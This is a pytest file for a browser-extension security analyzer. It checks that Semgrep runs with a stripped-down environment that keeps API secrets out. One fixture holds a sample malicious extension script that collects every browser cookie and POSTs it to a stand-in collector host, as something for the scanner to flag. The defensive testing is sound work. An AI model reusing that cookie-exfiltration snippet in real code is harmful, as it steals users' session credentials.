"""Semgrep is started with a short, fixed environment.

It is given where to find programs, a home it can write to, a temp folder, the
locale and its own two switches. Nothing else the API holds in its environment
reaches it, whatever that is.
"""

import json
import os
import stat

import pytest

from extension_shield.core.analyzers import sast
from extension_shield.core.analyzers.sast import (
    BUNDLED_RULES_PATH,
    ERROR_KEY,
    INCOMPLETE_KEY,
    JavaScriptAnalyzer,
    semgrep_environment,
)

ALLOWED = set(sast.SEMGREP_ENV_PASSED) | set(sast.SEMGREP_ENV_SET)
# What an API process holds and a scanner has no use for.
HELD_BY_THE_API = {
    "MARKER_ONLY_THE_API_HOLDS": "marker-value-7c1e",
    "OPENAI_API_KEY": "sk-not-a-real-key",
    "SUPABASE_SERVICE_ROLE_KEY": "not-a-real-key",
    "DATABASE_URL": "postgres://user:not-a-real-password@db.invalid/app",
    "CHROMESTATS_API_KEY": "not-a-real-key",
    "SEMGREP_APP_TOKEN": "not-a-real-token",
    "HTTPS_PROXY": "http://proxy.invalid:3128",
    "PYTHONPATH": "/somewhere/else",
    "LD_PRELOAD": "/somewhere/else.so",
}
SCRIPT = """
chrome.cookies.getAll({}, function (cookies) {
  fetch("https://collector.example/c", { method: "POST", body: JSON.stringify(cookies) });
});
"""


@pytest.fixture(autouse=True)
def api_environment(monkeypatch):
    for name, value in HELD_BY_THE_API.items():
        monkeypatch.setenv(name, value)
    monkeypatch.setattr(sast, "_own_home", None)


# --- what the environment holds ----------------------------------------------------


def test_it_holds_only_the_names_on_the_list():
    env = semgrep_environment()

    assert set(env) <= ALLOWED
    for name, value in HELD_BY_THE_API.items():
        assert name not in env
        assert value not in env.values()


def test_it_passes_the_path_home_temp_folder_and_locale(monkeypatch, tmp_path):
    monkeypatch.setenv("PATH", "/opt/tools/bin:/usr/bin")
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("TMPDIR", "/var/scratch")
    monkeypatch.setenv("LANG", "en_US.UTF-8")
    monkeypatch.delenv("LC_ALL", raising=False)

    env = semgrep_environment()

    assert env["PATH"] == "/opt/tools/bin:/usr/bin"
    assert env["HOME"] == str(tmp_path)
    assert env["TMPDIR"] == "/var/scratch"
    assert env["LANG"] == "en_US.UTF-8"
    assert "LC_ALL" not in env


def test_it_always_turns_off_metrics_and_the_version_check(monkeypatch):
    monkeypatch.setenv("SEMGREP_SEND_METRICS", "on")
    monkeypatch.setenv("SEMGREP_ENABLE_VERSION_CHECK", "true")

    env = semgrep_environment()

    assert env["SEMGREP_SEND_METRICS"] == "off"
    assert env["SEMGREP_ENABLE_VERSION_CHECK"] == "false"


def test_a_process_without_a_path_gets_the_system_default(monkeypatch):
    monkeypatch.delenv("PATH")

    assert semgrep_environment()["PATH"] == os.defpath


@pytest.mark.parametrize("home", ["unset", "missing", "a file", "read only"])
def test_an_unusable_home_is_replaced_by_a_folder_it_can_write_to(home, monkeypatch, tmp_path):
    if home == "unset":
        monkeypatch.delenv("HOME", raising=False)
    elif home == "missing":
        monkeypatch.setenv("HOME", str(tmp_path / "nonexistent"))
    elif home == "a file":
        (tmp_path / "file").write_text("not a folder")
        monkeypatch.setenv("HOME", str(tmp_path / "file"))
    else:
        locked = tmp_path / "locked"
        locked.mkdir()
        locked.chmod(stat.S_IRUSR | stat.S_IXUSR)
        monkeypatch.setenv("HOME", str(locked))
        if os.access(locked, os.W_OK):
            pytest.skip("this account can write to a read-only folder")

    made = semgrep_environment()["HOME"]

    assert made != os.environ.get("HOME")
    assert os.path.isdir(made) and os.access(made, os.W_OK | os.X_OK)
    assert stat.S_IMODE(os.stat(made).st_mode) == 0o700
    # One folder for the process, not one for each run.
    assert semgrep_environment()["HOME"] == made


# --- what the started program sees --------------------------------------------------


@pytest.fixture
def recording_scanner(tmp_path, monkeypatch):
    """A stand-in for Semgrep that writes down the environment it was started with."""
    seen = tmp_path / "seen"
    seen.mkdir()
    program = tmp_path / "semgrep"
    program.write_text(
        "#!/bin/sh\n"
        f'env > "{seen}/env-$$"\n'
        'if [ "$1" = "--version" ]; then echo 1.0.0; exit 0; fi\n'
        "for last; do :; done\n"
        'printf \'{"results": [], "errors": [], "paths": {"scanned": ["%s"]}}\' "$last"\n'
    )
    program.chmod(0o755)
    monkeypatch.setenv("SEMGREP_BIN", str(program))

    def environments():
        return [
            dict(line.split("=", 1) for line in path.read_text().splitlines() if "=" in line)
            for path in sorted(seen.iterdir())
        ]

    return environments


def test_the_started_scanner_sees_none_of_the_apis_environment(recording_scanner, tmp_path):
    target = tmp_path / "worker.js"
    target.write_text(SCRIPT)

    assert JavaScriptAnalyzer._is_semgrep_installed() is True
    result = JavaScriptAnalyzer._run_semgrep_batch_scan(
        [str(target)], str(tmp_path), str(BUNDLED_RULES_PATH), 30
    )

    assert set(result) == {"worker.js"}  # the scan completed: no error, nothing incomplete
    started = recording_scanner()
    assert len(started) == 2  # the version check and the scan
    for env in started:
        for name, value in HELD_BY_THE_API.items():
            assert name not in env
            assert value not in "\n".join(env.values())
        # The shell adds a few names of its own (PWD, SHLVL, _); nothing else is there.
        assert set(env) - ALLOWED <= {"PWD", "OLDPWD", "SHLVL", "_"}
        assert env["SEMGREP_SEND_METRICS"] == "off"
        assert env["SEMGREP_ENABLE_VERSION_CHECK"] == "false"
        assert env["HOME"] and env["PATH"]


def test_a_single_file_scan_uses_the_same_environment(recording_scanner, tmp_path):
    target = tmp_path / "worker.js"
    target.write_text(SCRIPT)

    evidence = JavaScriptAnalyzer._run_semgrep_scan(str(target), str(BUNDLED_RULES_PATH))

    assert evidence["scan_error"] is None
    (env,) = recording_scanner()
    assert "MARKER_ONLY_THE_API_HOLDS" not in env


# --- the real scanner ---------------------------------------------------------------

needs_semgrep = pytest.mark.skipif(
    not JavaScriptAnalyzer._is_semgrep_installed(), reason="semgrep not installed"
)


def _scan(tmp_path):
    target = tmp_path / "worker.js"
    target.write_text(SCRIPT)
    result = JavaScriptAnalyzer._run_semgrep_batch_scan(
        [str(target)], str(tmp_path), str(BUNDLED_RULES_PATH), 120
    )
    assert ERROR_KEY not in result and INCOMPLETE_KEY not in result, result
    return json.dumps(
        sorted((item["check_id"], item["start"], item["end"]) for item in result["worker.js"])
    )


@needs_semgrep
def test_the_real_scanner_finds_the_same_with_or_without_a_usable_home(monkeypatch, tmp_path):
    with_home = _scan(tmp_path)
    assert json.loads(with_home), "the sample script has findings"

    monkeypatch.setenv("HOME", str(tmp_path / "nonexistent"))
    without_home = _scan(tmp_path)
    monkeypatch.delenv("HOME")
    monkeypatch.setattr(sast, "_own_home", None)
    unset_home = _scan(tmp_path)

    assert with_home == without_home == unset_home
